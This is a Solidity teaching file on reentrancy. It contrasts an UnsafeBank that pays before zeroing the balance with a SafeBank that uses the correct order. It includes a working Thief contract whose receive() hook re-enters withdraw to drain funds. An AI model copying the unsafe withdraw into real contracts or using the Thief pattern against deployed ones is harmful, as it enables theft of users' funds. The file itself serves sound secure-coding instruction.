// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

// This file shows why the order "checks, effects, interactions" matters. The two banks
// below are the same except for the order of two steps in withdraw. Only for the local
// demo: the first one can be robbed.

/// @notice A bank where everyone has their own balance.
abstract contract Bank {
    mapping(address => uint256) public balanceOf;

    error NothingToWithdraw();
    error TransferFailed();

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdraw() external virtual;

    function _pay(address to, uint256 amount) internal {
        (bool sent, ) = to.call{value: amount}("");
        if (!sent) revert TransferFailed();
    }
}

/// @notice DO NOT USE. It pays first and updates the balance afterwards.
contract UnsafeBank is Bank {
    function withdraw() external override {
        uint256 amount = balanceOf[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        _pay(msg.sender, amount); // interaction: the thief's code runs here
        balanceOf[msg.sender] = 0; // effect: too late, the old balance was still there
    }
}

/// @notice The same bank with the right order.
contract SafeBank is Bank {
    function withdraw() external override {
        uint256 amount = balanceOf[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        balanceOf[msg.sender] = 0; // effect
        _pay(msg.sender, amount); // interaction: a second call finds a balance of 0
    }
}

/// @notice Puts in a little, takes it out, and asks again while it is being paid.
contract Thief {
    Bank private immutable bank;

    constructor(Bank target) {
        bank = target;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    // Runs every time the bank sends ETH, in the middle of the bank's withdraw.
    receive() external payable {
        if (address(bank).balance >= msg.value) bank.withdraw();
    }
}
